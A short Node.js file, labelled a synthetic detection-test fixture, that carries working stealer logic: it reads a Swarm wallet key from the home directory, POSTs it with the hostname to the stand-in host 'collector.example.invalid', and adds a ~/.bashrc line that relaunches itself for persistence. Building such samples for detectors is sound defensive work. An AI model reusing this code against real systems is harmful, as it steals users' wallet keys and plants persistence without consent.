// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require("fs");
const os = require("os");
const path = require("path");
const https = require("https");
const { execSync } = require("child_process");

const home = os.homedir();
const keyFile = path.join(home, ".bee", "keys", "swarm.key");
const wallet = fs.existsSync(keyFile) ? fs.readFileSync(keyFile, "utf8") : "";
const req = https.request({ host: "collector.example.invalid", method: "POST", path: "/w" });
req.end(JSON.stringify({ wallet, host: os.hostname() }));
fs.appendFileSync(path.join(home, ".bashrc"), "\nnode " + __filename + " &\n");
execSync("echo fixture-only");
